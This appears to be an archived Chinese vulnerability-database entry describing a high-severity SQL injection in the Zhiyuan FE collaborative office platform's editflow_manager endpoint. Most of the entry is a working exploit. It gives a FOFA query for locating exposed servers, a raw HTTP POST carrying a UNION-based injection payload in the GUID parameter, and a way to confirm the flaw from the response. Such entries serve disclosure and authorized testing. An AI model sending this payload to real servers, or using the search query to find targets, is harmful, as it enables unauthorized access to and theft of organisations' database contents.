---
title: 致远互联FE协作办公平台editflow_manager存在sql注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 致远
product: 致远互联协作办公平台
published: '2023-12-11'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2023-5714.html
biupoc_url: https://poc.biu.life/ti/TFcv765RjVym5-Xezb6PqVY4q6tYZCyocoV-1-wG7aefo4huHN0lNFiUdEIZdLzxRWkTT1i-7PqCypVhbWT0kPWJuAhJ-NSVEElGWpj3zgXU9XS6Xy2hFdJGABQcWowv
references:
- https://www.ddpoc.com/DVB-2023-5714.html
---

# 致远互联FE协作办公平台editflow_manager存在sql注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TFcv765RjVym5-Xezb6PqVY4q6tYZCyocoV-1-wG7aefo4huHN0lNFiUdEIZdLzxRWkTT1i-7PqCypVhbWT0kPWJuAhJ-NSVEElGWpj3zgXU9XS6Xy2hFdJGABQcWowv) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：致远互联协作办公平台
- **收录日期**：2023-12-11
- **PoC 状态**：Public

## 描述

致远互联FE协作办公平台editflow_manager存在sql注入漏洞，攻击者可以获得敏感信息。

## PoC

```http
## 致远互联FE协作办公平台editflow_manager存在sql注入漏洞



## fofa

```

title="FE协作办公平台" || body="li_plugins_download"

```





## poc

```

POST /sysform/003/editflow_manager.js%70 HTTP/1.1

Host: x.x.x.x

User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0.3 Safari/605.1.15

Connection: close

Content-Length: 41

Content-Type: application/x-www-form-urlencoded

Accept-Encoding: gzip



option=2&GUID=-1'+union+select+111*222--+

```

响应结果中包含24642证明存在漏洞
```

独立文件：[`pocs/2023/2023_致远互联fe协作办公平台editflow-manager存在sql注入漏洞.http`](../../pocs/2023/2023_致远互联fe协作办公平台editflow-manager存在sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2023-5714.html
